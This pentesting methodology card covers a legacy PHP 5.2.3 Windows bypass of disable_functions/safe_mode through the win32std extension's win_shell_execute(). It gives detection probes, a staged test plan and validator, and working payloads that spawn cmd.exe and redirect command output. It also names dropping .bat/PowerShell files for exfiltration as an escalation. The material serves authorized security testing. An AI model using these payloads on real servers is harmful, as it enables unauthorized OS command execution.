# PHP 5.2.3 Win32std ext Protections Bypass

`network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-php-5.2.3-win32std-ext-protections-bypass.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-php-5.2.3-win32std-ext-protections-bypass.md)

> A legacy Windows-only disable_functions/safe_mode bypass that abuses the win32std PECL extension's win_shell_execute() to spawn processes (e.g. cmd.exe) outside PHP's disabled builtin set.

## Fire when you see (fingerprints)
- Windows PHP target, very old branch where safe_mode still exists (PoC tested on PHP 5.2.3 / Windows XP SP2)
- phpinfo() or extension list shows win32std loaded
- disable_functions blocks system/exec etc. but win_shell_execute is still exported
- get_extension_funcs('win32std') includes win_shell_execute (NOT just win_beep/win_play_wav/win_create_link)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* a Windows PHP target on a very old (safe_mode-era) branch where you ALREADY have arbitrary PHP execution and disable_functions blocks system/exec. *do:* confirm OS=Windows (phpinfo `PHP_OS`, `\`-paths, `X-Powered-By`) and the legacy PHP branch. *expect:* Windows + old PHP. *→* pass: P1 · fail (Linux, or modern PHP): class absent — on modern Windows PHP the pivot is CVE-2024-4577 PHP-CGI arg injection (Related), not this; stop.
- [P0.2] controlled host; proxy on; baseline via the foothold: confirm you can run arbitrary PHP but `system("cmd.exe")` is blocked (the PoC's own sanity check).

**P1 · Surface mapping**
- [P1.1] single surface — the PHP-exec foothold itself (webshell, upload, include, unserialize gadget) plus the loaded `win32std` extension; there is no external endpoint to enumerate.

**P2 · Detection probes**
- [P2.1] *do:* `var_dump(extension_loaded('win32std'))`, `print_r(get_extension_funcs('win32std'))`, `function_exists('win_shell_execute')`. *expect:* `win_shell_execute` present in the exported list — NOT merely `win_beep`/`win_play_wav`/`win_create_link`. *→* pass: P3 · fail: extension absent or the function dropped by a PHP7/8 fork → the card's headline false positive, refute.

**P3 · Confirmation**
- [P3.1] *do:* call `win_shell_execute(cmd.exe, '', '/c (whoami && hostname) > C:\\Windows\\Temp\\<nonce>.txt 2>&1', …)` (see Payloads), then `file_get_contents` the sink. baseline = `system("cmd.exe")` still fails. *expect:* whoami/hostname text in the sink → a process spawned outside the disabled builtin set. *→* pass: P4. floor: benign marker + unique temp filename only.

**P4 · Exploitation ladder**
- [P4.1] read rung: `whoami /all & hostname & ver` via the redirected sink. *expect:* output as the web-server identity (IUSR/service account) → OS command exec despite disable_functions/safe_mode. STOP — one benign marker is the proof. floor: no data exfil.
- [P4.2] (reference-only) drop a one-shot `.bat`/PowerShell + exfil redirection (card Escalation): NAME it, do not fire on a live BB target. floor: ⛔ dropper/persistence = out-of-floor — operator-approval + controlled host only.

**P5 · Escalation & chaining**
- [P5.1] ceiling = OS command exec as the web-server token (impact scales with that token); child-process FS access is bound by OS perms, not open_basedir. If `win32std` is absent, pivot to sibling disable_functions-bypass cards; on a modern Windows PHP target pivot to CVE-2024-4577 (Related) — a different path, not this extension.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: extension/func dump proving `win_shell_execute` is exported, baseline `system()` blocked, the raw PHP-exec req, the sink file with whoami/hostname, screenshot/HAR. Run the 8-gate. Severity = demonstrated ceiling (authed RCE amplifier, legacy); expect this to be N/A on any non-legacy target.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (most often "refuted — win32std not loaded / `win_shell_execute` dropped" or "N/A — not a legacy Windows target") with evidence ref to this card's `## Live results` and engagement memory; refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** benign Windows command output (`whoami`/`hostname`) appears in the nonce temp file that `win_shell_execute(...,'/c (whoami && hostname) > <nonce>.txt 2>&1',...)` redirected stdout/stderr into, read back once via `file_get_contents`, WHILE the baseline `system("cmd.exe")` stays blocked — a process spawned outside the disabled builtin set. `win_shell_execute` returns only a bool, so the redirected sink file is the signal, never the return value. An OOB token confirms a blind spawn.
- **Success shapes:** Windows command output — `whoami` (web-server token, e.g. `nt authority\…` / `IUSR` / service account), `hostname`, `ver`, rendered from the redirected sink. RCE class, Windows-only PoC — a Linux `uid=` shape is N/A here. True negative (refute at detection, NOT a failed oracle): `win_shell_execute` not exported (only `win_beep`/`win_play_wav`/`win_create_link` on a PHP7/8 fork).
- **Benign proof (floor):** one benign marker — `whoami`/`hostname` redirected to a unique-nonce `C:\Windows\Temp\<nonce>.txt`, read once; stop at proof. No `.bat`/PowerShell dropper, no exfil redirection, no persistence.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — OS command exec as the web-server token despite disable_functions/safe_mode (authed RCE amplifier; precondition = win32std loaded + `win_shell_execute` exported + legacy Windows PHP, recorded separately, not folded into the band).
- **Fallback:** clean deterministic oracle (Windows command output in the redirected sink vs baseline `system()` blocked; OOB token for a blind spawn).

**Dedup:** per-input · key = the PHP-exec foothold + win32std `win_shell_execute` spawn primitive on host+SAPI (each distinct disable_functions-bypass mechanism/foothold is its own finding; clone hosts are twins) (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- var_dump(extension_loaded('win32std'));
- print_r(get_extension_funcs('win32std'));
- var_dump(function_exists('win_shell_execute'));
- Sanity-check that normal execution is blocked: system("cmd.exe"); should fail while win_shell_execute still runs


## Exploitation
- Call win_shell_execute to launch an absolute or relative path to cmd.exe: win_shell_execute("..\\..\\..\\..\\windows\\system32\\cmd.exe");
- win_shell_execute(string absolute_path[, string action, string args, string dir]) wraps Windows shell actions, reaching the OS outside the disabled builtin set
- For command OUTPUT (the function returns only a bool), redirect stdout/stderr to a writable file and read it back with file_get_contents()


## Escalation
- Process runs as the web-server identity (IUSR, apache, LocalSystem, service account) — impact scales with that token
- Drop a one-shot .bat or PowerShell command into a writable dir and use redirection for exfiltration; child process file access is bound by OS perms, not PHP open_basedir


## Bypasses
- disable_functions only blocks explicitly listed PHP internals; a third-party extension helper reaching the OS is outside that set unless the admin removes the extension or blocks the exact entry point
- Bypasses safe_mode and open_basedir for the spawned child since OS permissions, not PHP, govern it


## Payloads
```
win_shell_execute("..\\..\\..\\..\\windows\\system32\\cmd.exe");
win_shell_execute('C:\\Windows\\System32\\cmd.exe','','/c (whoami && hostname) > "C:\\Windows\\Temp\\ht-win32std.txt" 2>&1','C:\\Windows\\Temp');
echo nl2br(htmlentities(@file_get_contents($tmp)));
```


## Tools
- win32std PECL extension (win_shell_execute)
- shinnai PoC (Exploit-DB mirror 4218)


## Notes
- Common false positive: seeing win32std and assuming RCE — verify win_shell_execute is actually exported; PHP7/8 community forks may drop it
- win32std PECL package was 1.0 beta (2003), now unmaintained
- Legacy/CTF/abandoned-hosting relevance only; safe_mode was removed in later PHP
- On modern Windows PHP the relevant pivot is usually a different bug, e.g. CVE-2024-4577 PHP-CGI argument injection


## Related
- disable_functions / open_basedir bypass parent (README.md)
- legacy-php-safe-mode-bypasses.md (Windows PHP 5.2.9 command-path bypass)
- CVE-2024-4577 PHP-CGI argument injection (DEVCORE)
- disable_functions-bypass-php-7.0-7.4-nix-only.md
